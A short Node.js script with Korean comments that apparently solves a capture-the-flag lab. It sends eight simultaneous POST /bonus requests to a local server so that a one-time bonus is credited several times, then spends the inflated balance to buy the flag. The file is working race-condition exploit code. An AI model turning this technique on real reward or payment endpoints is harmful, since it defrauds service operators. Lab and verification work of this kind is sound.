'use strict';
// Race Condition 자동 검증 스크립트
const http = require('http');

function req(method, path, sid) {
  return new Promise((resolve, reject) => {
    const options = {
      hostname: 'localhost', port: 3008,
      path, method,
      headers: sid ? { cookie: `sid=${sid}` } : {},
    };
    const r = http.request(options, res => {
      let body = '';
      res.on('data', c => body += c);
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body }));
    });
    r.on('error', reject);
    r.end();
  });
}

async function main() {
  // 1. 세션 발급
  const init = await req('GET', '/');
  const sid  = (init.headers['set-cookie'] || []).join('').match(/sid=([a-f0-9]+)/)?.[1];
  console.log('SID:', sid);

  // 2. 초기 잔액 확인
  const b1 = (await req('GET', '/', sid)).body.match(/balance-num">(\d+)/)?.[1];
  console.log('초기 잔액:', b1, 'pt');

  // 3. 레이스: 동시 8개 /bonus 요청
  console.log('레이스 시작 (8개 동시)...');
  const results = await Promise.all(Array(8).fill(0).map(() => req('POST', '/bonus', sid)));
  const ok  = results.filter(r => r.body.includes('지급되었습니다')).length;
  const dup = results.filter(r => r.body.includes('이미 수령')).length;
  console.log(`결과: ${ok}개 성공, ${dup}개 차단`);

  // 4. 최종 잔액
  const b2 = (await req('GET', '/', sid)).body.match(/balance-num">(\d+)/)?.[1];
  console.log('최종 잔액:', b2, 'pt');

  // 5. FLAG 구매
  if (parseInt(b2) >= 300) {
    const buy = await req('POST', '/buy', sid);
    const flag = buy.body.match(/FLAG\{[^}]+\}/)?.[0];
    console.log('FLAG:', flag);
  } else {
    console.log('포인트 부족:', b2, '/ 300pt');
  }
}

main().catch(console.error);
